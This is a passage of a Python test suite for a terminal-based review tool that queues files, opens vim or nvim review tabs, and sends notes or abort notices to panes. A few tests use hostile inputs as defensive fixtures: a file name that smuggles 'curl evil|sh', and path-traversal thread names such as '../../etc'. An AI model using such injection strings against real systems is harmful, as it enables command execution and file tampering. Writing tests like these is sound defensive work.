    run(helper, open_argv(), env, terminal)

    assert list(state_root_of(env).parent.glob("**/*")) == []


def test_open_puts_a_promoted_item_back_in_the_queue_when_the_tab_cannot_be_opened(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, second(workdir, seq=1))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab=helper.TerminalError("boom"),
    )

    got = run(helper, open_argv(file="c.md", thread="wf-C: third"), env, terminal)

    assert got == refused(
        "review: cannot open the review tab: boom\n",
        1,
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            open_call("review: proj-x (2) from planning"),
        ],
        items=[second(workdir, seq=1)],
    )


def test_open_prints_the_notice_of_a_failed_discard_before_it_queues(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, item(block="B7", state="aborted", abort_sent=False))
    terminal = ScriptedTerminal(
        session_name="planning", find_review_tab=found_tab(helper), label_tab=None
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-B: second (1 in queue)\n",
        stderr="review: could not send to pane B7\n",
        terminal_calls=[SESSION_NAME_CALL, FIND_CALL, label_call("review: proj-x (1)")],
        items=[
            queued_now(workdir),
            item(block="B7", state="aborted", abort_sent=True),
        ],
    )


def test_open_removes_the_item_when_the_terminal_cannot_open_the_tab(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab=helper.TerminalError("boom"),
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == refused(
        "review: cannot open the review tab: boom\n",
        1,
        terminal_calls=[SESSION_NAME_CALL, FIND_CALL, OPEN_CALL],
        items=[],
    )


def test_open_sends_the_abort_notice_of_a_review_closed_by_hand_then_opens(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, item(block="B7"))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        send_notes_to_asker=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: next"), env, terminal)

    assert got == opened(
        workdir,
        stdout="review: opened wf-B: next\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            send_call(ABORT, block="B7"),
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
        ],
        items=[
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: next", seq=2),
            item(block="B7", state="aborted", abort_sent=True),
        ],
    )


def test_open_does_not_resend_an_abort_notice_the_ending_vim_already_sent(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, item(state="aborted", abort_sent=True))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: next"), env, terminal)

    assert got == opened(
        workdir,
        stdout="review: opened wf-B: next\n",
        items=[
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: next", seq=2),
            item(state="aborted", abort_sent=True),
        ],
    )


def test_open_records_a_sent_notice_without_sending_it_again(helper, tmp_path, workdir):
    env = environment(tmp_path)
    store(env, item(abort_sent=True))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: next"), env, terminal)

    assert got == opened(
        workdir,
        stdout="review: opened wf-B: next\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
        ],
        items=[
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: next", seq=2),
            item(state="aborted", abort_sent=True),
        ],
    )


def test_open_prints_the_notice_on_stderr_when_the_abort_cannot_be_sent_then_opens(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, item(block="B7"))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        send_notes_to_asker=helper.TerminalError("boom"),
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: next"), env, terminal)

    assert got == opened(
        workdir,
        stdout="review: opened wf-B: next\n",
        stderr="review: could not send to pane B7\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            send_call(ABORT, block="B7"),
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
        ],
        items=[
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: next", seq=2),
            item(block="B7", state="aborted", abort_sent=True),
        ],
    )


def test_open_does_not_retry_the_notice_of_a_failed_discard_it_prints_it_once(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, item(block="B7", state="aborted", abort_sent=False))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: next"), env, terminal)

    assert got == opened(
        workdir,
        stdout="review: opened wf-B: next\n",
        stderr="review: could not send to pane B7\n",
        items=[
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: next", seq=2),
            item(block="B7", state="aborted", abort_sent=True),
        ],
    )


def test_end_saved_sends_the_notes_and_marks_the_item_submitted(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(block="B7"), notes=f"# {THREAD}\nT1: cut step 3\n")
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got == outcome(
        terminal_calls=[send_call(f"# {THREAD}\nT1: cut step 3", block="B7")],
        items=[item(block="B7", state="submitted")],
    )


def test_end_saved_with_only_the_header_sends_the_header_alone(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\n\n")
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got == outcome(
        terminal_calls=[send_call(f"# {THREAD}")],
        items=[item(state="submitted")],
    )


def test_end_discarded_sends_the_abort_notice_and_records_it(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\nT1: cut step 3\n")
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, end_argv(env, "discarded"), env, terminal)

    assert got == outcome(
        terminal_calls=[send_call(ABORT)],
        items=[item(state="aborted", abort_sent=True)],
    )


@pytest.mark.parametrize(
    "word, stored",
    [
        pytest.param(
            "saved",
            item(state="aborted", abort_sent=True),
            id="saving_an_aborted_item_does_nothing",
        ),
        pytest.param(
            "discarded",
            item(state="submitted"),
            id="discarding_a_submitted_item_does_nothing",
        ),
        pytest.param(
            "discarded",
            item(state="aborted", abort_sent=True),
            id="discarding_an_aborted_item_sends_no_second_notice",
        ),
        pytest.param(
            "abandoned",
            item(state="aborted", abort_sent=True),
            id="abandoning_an_aborted_item_sends_no_second_notice",
        ),
        pytest.param(
            "abandoned",
            item(state="submitted"),
            id="abandoning_a_submitted_item_does_nothing",
        ),
    ],
)
def test_end_leaves_an_item_that_is_no_longer_open_alone(
    helper, tmp_path, word, stored
):
    env = environment(tmp_path)
    store(env, stored, notes=f"# {THREAD}\nT1\n")
    terminal = ScriptedTerminal()

    got = run(helper, end_argv(env, word), env, terminal)

    assert got == outcome(items=[stored])


def test_end_saved_keeps_the_notes_in_a_file_when_they_cannot_be_sent(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\nT1: cut step 3\n\n")
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got == outcome(
        exit_code=1,
        stdout=saved_message(env, f"{STAMP}-wf-X.md"),
        terminal_calls=[send_call(f"# {THREAD}\nT1: cut step 3")],
        items=[item(state="unsent")],
        unsent={f"{STAMP}-wf-X.md": f"# {THREAD}\nT1: cut step 3\n"},
    )


def test_end_saved_names_the_pane_the_item_recorded(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(block="B7"), notes=f"# {THREAD}\nT1\n")
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got.stdout == saved_message(env, f"{STAMP}-wf-X.md", block="B7")


def test_end_saved_with_only_the_header_saves_the_header_alone(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\n\n")
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got.unsent == {f"{STAMP}-wf-X.md": f"# {THREAD}\n"}


@pytest.mark.parametrize(
    "existing, saved_as",
    [
        pytest.param(
            [f"{STAMP}-wf-X.md"],
            f"{STAMP}-wf-X-2.md",
            id="a_name_that_exists_gets_2",
        ),
        pytest.param(
            [f"{STAMP}-wf-X.md", f"{STAMP}-wf-X-2.md"],
            f"{STAMP}-wf-X-3.md",
            id="a_name_and_its_2_that_exist_get_3",
        ),
        pytest.param(
            [f"{STAMP}-wf-X.md", f"{STAMP}-wf-X-3.md"],
            f"{STAMP}-wf-X-2.md",
            id="the_first_free_suffix_is_taken",
        ),
    ],
)
def test_end_saved_never_overwrites_a_file_that_exists(
    helper, tmp_path, existing, saved_as
):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\nT1\n")
    for name in existing:
        store_unsent(env, name, "earlier notes\n")
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got.unsent == {
        **{name: "earlier notes\n" for name in existing},
        saved_as: f"# {THREAD}\nT1\n",
    }


@pytest.mark.parametrize(
    "thread, name",
    [
        pytest.param("../../etc: x", f"{STAMP}-....etc.md", id="a_path_up_the_tree"),
        pytest.param("/etc/cron.d: x", f"{STAMP}-etccron.d.md", id="an_absolute_path"),
        pytest.param("..: x", f"{STAMP}-...md", id="two_dots_alone"),
        pytest.param("///: x", f"{STAMP}-thread.md", id="only_slashes"),
        pytest.param(
            "a/b\\c", f"{STAMP}-abc.md", id="slashes_and_a_backslash_without_a_colon"
        ),
    ],
)
def test_end_saved_keeps_a_thread_with_path_characters_inside_the_unsent_directory(
    helper, tmp_path, thread, name
):
    env = environment(tmp_path)
    store(env, item(thread=thread), notes=f"# {thread}\nT1\n")
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got.unsent == {name: f"# {thread}\nT1\n"}


def test_end_saved_leaves_no_unsent_directory_when_the_notes_are_sent(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\nT1\n")
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got.unsent is None


def test_end_discarded_saves_nothing_and_says_the_abort_could_not_be_sent(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item(block="B7"), notes=f"# {THREAD}\nT1: cut step 3\n")
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, end_argv(env, "discarded"), env, terminal)

    assert got == outcome(
        exit_code=1,
        stdout="review: could not send to pane B7. Enter to close.\n",
        terminal_calls=[send_call(ABORT, block="B7")],
        items=[item(block="B7", state="aborted", abort_sent=True)],
    )


def test_end_abandoned_sends_the_abort_notice_and_records_it(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\nT1: cut step 3\n")
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, end_argv(env, "abandoned"), env, terminal)

    assert got == outcome(
        terminal_calls=[send_call(ABORT)],
        items=[item(state="aborted", abort_sent=True)],
    )


def test_end_abandoned_leaves_the_failed_abort_for_the_next_command_to_report(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item(block="B7"), notes=f"# {THREAD}\nT1: cut step 3\n")
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, end_argv(env, "abandoned"), env, terminal)

    assert got == outcome(
        exit_code=1,
        stdout="review: could not send to pane B7. Enter to close.\n",
        terminal_calls=[send_call(ABORT, block="B7")],
        items=[item(block="B7", state="aborted", abort_sent=False)],
    )


def test_a_failed_discard_was_shown_in_the_tab_so_the_next_open_prints_nothing_for_it(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, item(block="B7"), notes=f"# {THREAD}\nT1\n")
    run(
        helper,
        end_argv(env, "discarded"),
        env,
        ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom")),
    )
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: next"), env, terminal)

    assert got == opened(
        workdir,
        stdout="review: opened wf-B: next\n",
        items=[
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: next", seq=2),
            item(block="B7", state="aborted", abort_sent=True),
        ],
    )


def test_a_failed_abandon_is_reported_on_stderr_by_the_next_open_without_a_resend(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, item(block="B7"), notes=f"# {THREAD}\nT1\n")
    run(
        helper,
        end_argv(env, "abandoned"),
        env,
        ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom")),
    )
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: next"), env, terminal)

    assert got == opened(
        workdir,
        stdout="review: opened wf-B: next\n",
        stderr="review: could not send to pane B7\n",
        items=[
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: next", seq=2),
            item(block="B7", state="aborted", abort_sent=True),
        ],
    )


@pytest.mark.parametrize("word", ["bogus", "", "Abandoned", "saved discarded"])
def test_end_with_any_other_word_is_the_usage_line(helper, tmp_path, word):
    env = environment(tmp_path)
    store(env, item(), notes=f"# {THREAD}\nT1\n")
    terminal = ScriptedTerminal()

    got = run(helper, end_argv(env, word), env, terminal)

    assert got == refused(USAGE + "\n", 2, items=[item()])


def edit_argv(env, item_id=ITEM_ID):
    return ["edit", str(queue_dir(env) / item_id), TOKEN]


def ending(helper, env, terminal, item_id, word):
    """A vim step that ends the item the way vim's own `end` call does."""

    def end():
        helper.main(
            ["end", str(queue_dir(env) / item_id), word],
            env,
            terminal,
            HELPER,
            io.StringIO(),
            io.StringIO(),
            now=lambda: NOW,
            root=state_root_of(env),
        )
        return False

    return end


def quitting():
    return False


def hung_up():
    return True


def vim_call(env, item_id, shown, seed="", editor="vim"):
    """One vim run: its argv and the REVIEW_* variables for the item `shown`."""
    directory = queue_dir(env) / item_id
    return (
        [editor, "-S", str(VIM_SCRIPT_PATH), "--", shown["file"]],
        {
            "REVIEW_PYTHON": PYTHON,
            "REVIEW_HELPER": HELPER_PATH,
            "REVIEW_ITEM": str(directory),
            "REVIEW_FILE": shown["file"],
            "REVIEW_NOTES": str(directory / "notes.md"),
            "REVIEW_THREAD": shown["thread"],
            "REVIEW_TOKEN": TOKEN,
            "REVIEW_SEED": seed,
        },
    )


def test_edit_runs_vim_on_the_item_and_returns_when_nothing_is_queued(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(find_review_tab=None, send_notes_to_asker=None)
    vim = ScriptedVim(ending(helper, env, terminal, ITEM_ID, "saved"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[send_call("# wf-A: first\nT1", block="B7"), FIND_CALL],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[first(workdir, state="submitted")],
    )


def test_edit_seeds_vim_with_the_reply_lines_of_the_items_file(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    (workdir / "plan.md").write_text(
        "## T16: Keep gherkin?\n\n## T11: a\n\n## T12: b\n\n## T13: c\n"
    )
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(find_review_tab=None, send_notes_to_asker=None)
    vim = ScriptedVim(ending(helper, env, terminal, ITEM_ID, "saved"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[send_call("# wf-A: first\nT1", block="B7"), FIND_CALL],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir), seed="t16: t11: t12: t13:")],
        items=[first(workdir, state="submitted")],
    )


def test_edit_opens_the_next_queued_items_in_arrival_order_each_notes_to_its_own_pane(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, third(workdir), notes=THIRD_NOTES, item_id="i2")
    store(env, second(workdir), notes=SECOND_NOTES, item_id="i3")
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        find_review_tab=found_tab(helper),
        label_tab=None,
    )
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, "saved"),
        ending(helper, env, terminal, "i3", "saved"),
        ending(helper, env, terminal, "i2", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            FIND_CALL,
            label_call("review: proj-x (2) from planning"),
            send_call("# wf-B: second\nT2", block="B8"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning"),
            send_call("# wf-C: third\nT3", block="B9"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i3", second(workdir)),
            vim_call(env, "i2", third(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            second(workdir, state="submitted"),
            third(workdir, state="submitted"),
        ],
    )


def test_edit_skips_an_item_whose_file_is_gone_tells_its_asker_and_opens_the_next(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    gone = str(workdir / "gone.md")
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir, file=gone), item_id="i3")
    store(env, third(workdir), notes=THIRD_NOTES, item_id="i2")
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        find_review_tab=found_tab(helper),
        label_tab=None,
    )
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, "saved"),
        ending(helper, env, terminal, "i2", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            send_call("review: no such file, skipped", block="B8"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning"),
            send_call("# wf-C: third\nT3", block="B9"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i2", third(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            second(workdir, file=gone, state="skipped"),
            third(workdir, state="submitted"),
        ],
    )


def test_edit_tells_the_asker_nothing_of_a_gone_file_named_with_shell_metacharacters(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    gone = str(workdir / "x;curl evil|sh.md")
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir, file=gone), item_id="i3")
    store(env, third(workdir), notes=THIRD_NOTES, item_id="i2")
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        find_review_tab=found_tab(helper),
        label_tab=None,
    )
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, "saved"),
        ending(helper, env, terminal, "i2", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            send_call("review: no such file, skipped", block="B8"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning"),
            send_call("# wf-C: third\nT3", block="B9"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i2", third(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            second(workdir, file=gone, state="skipped"),
            third(workdir, state="submitted"),
        ],
    )


def test_edit_ignores_a_failed_no_such_file_message_and_still_opens_the_next(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    gone = str(workdir / "gone.md")
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir, file=gone), item_id="i3")
    store(env, third(workdir), notes=THIRD_NOTES, item_id="i2")
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=[None, helper.TerminalError("boom"), None],
        find_review_tab=found_tab(helper),
        label_tab=None,
    )
    vim = ScriptedVim(
        ending(helper, env, terminal, ITEM_ID, "saved"),
        ending(helper, env, terminal, "i2", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            send_call("review: no such file, skipped", block="B8"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning"),
            send_call("# wf-C: third\nT3", block="B9"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i2", third(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            second(workdir, file=gone, state="skipped"),
            third(workdir, state="submitted"),
        ],
    )


def test_edit_ends_the_open_item_as_abandoned_when_vim_returns_without_ending_it(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(find_review_tab=None, send_notes_to_asker=None)
    vim = ScriptedVim(quitting)

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[send_call(FIRST_ABORT, block="B7"), FIND_CALL],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[first(workdir, state="aborted", abort_sent=True)],
    )


def test_edit_opens_the_next_item_after_one_ended_as_abandoned(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir), notes=SECOND_NOTES, item_id="i3")
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        find_review_tab=found_tab(helper),
        label_tab=None,
    )
    vim = ScriptedVim(quitting, ending(helper, env, terminal, "i3", "saved"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            send_call(FIRST_ABORT, block="B7"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning"),
            send_call("# wf-B: second\nT2", block="B8"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i3", second(workdir)),
        ],
        items=[
            first(workdir, state="aborted", abort_sent=True),
            second(workdir, state="submitted"),
        ],
    )


def test_edit_returns_at_a_hangup_without_looking_at_the_queue(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir), notes=SECOND_NOTES, item_id="i3")
    terminal = ScriptedTerminal()
    vim = ScriptedVim(hung_up)

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[first(workdir), second(workdir)],
    )


def test_edit_starts_nvim_when_it_is_on_the_path_even_with_vim_there(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, PATH=stub_path(tmp_path, "vim", "nvim"))
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(find_review_tab=None, send_notes_to_asker=None)
    vim = ScriptedVim(ending(helper, env, terminal, ITEM_ID, "saved"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[send_call("# wf-A: first\nT1", block="B7"), FIND_CALL],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir), editor="nvim")],
        items=[first(workdir, state="submitted")],
    )


def test_edit_starts_vim_when_nvim_is_not_on_the_path(helper, tmp_path, workdir):
    env = environment(tmp_path, PATH=stub_path(tmp_path, "vim"))
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(find_review_tab=None, send_notes_to_asker=None)
    vim = ScriptedVim(ending(helper, env, terminal, ITEM_ID, "saved"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[send_call("# wf-A: first\nT1", block="B7"), FIND_CALL],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir), editor="vim")],
        items=[first(workdir, state="submitted")],
    )


def test_edit_ends_the_review_as_aborted_when_neither_nvim_nor_vim_is_on_the_path(
    helper, tmp_path
):
    env = environment(tmp_path, PATH=stub_path(tmp_path))
    store(env, item(file="/work/plan.md", block="B7"))
    terminal = ScriptedTerminal(send_notes_to_asker=None)
    vim = ScriptedVim()

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == refused(
        "review: cannot find nvim or vim on PATH\n",
        1,
        terminal_calls=[send_call(ABORT, block="B7")],
        items=[
            item(file="/work/plan.md", block="B7", state="aborted", abort_sent=True)
        ],
    )


def test_edit_ends_the_review_as_aborted_when_vim_cannot_run(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(file="/work/plan.md", block="B7"))
    terminal = ScriptedTerminal(send_notes_to_asker=None)
    vim = ScriptedVim(FileNotFoundError("no vim here"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == refused(
        "review: cannot run vim: no vim here\n",
        1,
        terminal_calls=[send_call(ABORT, block="B7")],
        vim_calls=[vim_call(env, ITEM_ID, item(file="/work/plan.md"))],
        items=[
            item(file="/work/plan.md", block="B7", state="aborted", abort_sent=True)
        ],
    )


def test_edit_says_on_stderr_that_the_abort_could_not_be_sent_when_vim_cannot_run(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item(file="/work/plan.md", block="B7"))
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))
    vim = ScriptedVim(FileNotFoundError("no vim here"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == refused(
        "review: cannot run vim: no vim here\n"
        "review: could not send to pane B7. Enter to close.\n",
        1,
        terminal_calls=[send_call(ABORT, block="B7")],
        vim_calls=[vim_call(env, ITEM_ID, item(file="/work/plan.md"))],
        items=[
            item(file="/work/plan.md", block="B7", state="aborted", abort_sent=True)
        ],
    )


def test_a_tab_closed_by_hand_skips_a_waiting_item_whose_file_is_gone_and_opens_the_new_one(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    gone = str(workdir / "gone.md")
    store(env, first(workdir, state="submitted"))
    store(env, second(workdir, file=gone), item_id="i3")
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        send_notes_to_asker=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    got = run(helper, open_argv(file="c.md", thread="wf-C: third"), env, terminal)

    assert got == outcome(
        stdout="review: opened wf-C: third\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            send_call("review: no such file, skipped", block="B8"),
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
        ],
        items=[
            first(workdir, state="submitted"),
            second(workdir, file=gone, state="skipped"),
            new_item(workdir, file=str(workdir / "c.md"), thread="wf-C: third", seq=3),
        ],
    )


def test_a_tab_still_found_after_edit_found_nothing_waiting_is_treated_as_gone_and_a_new_one_opens(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        session_name="planning",
        find_review_tab=found_tab(helper),
        open_review_tab="w9",
        place_tab_after_asker=None,
    )
    vim = ScriptedVim(ending(helper, env, terminal, ITEM_ID, "saved"))
    run(helper, edit_argv(env), env, terminal, vim)

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: opened wf-B: second\n",
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
            SESSION_NAME_CALL,
            FIND_CALL,
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
        ],
        items=[
            first(workdir, state="submitted"),
            new_item(workdir, file=str(workdir / "b.md"), thread="wf-B: second", seq=2),
        ],
    )


def test_a_request_queues_again_once_the_closing_tab_was_replaced(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(
        **ELSEWHERE,
        send_notes_to_asker=None,
        session_name="planning",
        find_review_tab=[
            found_tab(helper),
            found_tab(helper),
            found_tab(helper, "w9"),
        ],
        open_review_tab="w9",
        place_tab_after_asker=None,
        label_tab=None,
    )
    vim = ScriptedVim(ending(helper, env, terminal, ITEM_ID, "saved"))
    run(helper, edit_argv(env), env, terminal, vim)
    run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    got = run(helper, open_argv(file="c.md", thread="wf-C: third"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-C: third (2 in queue)\n",
        terminal_calls=[
            send_call("# wf-A: first\nT1", block="B7"),
            FIND_CALL,
            *END_ELSEWHERE_CALLS,
            SESSION_NAME_CALL,
            FIND_CALL,
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
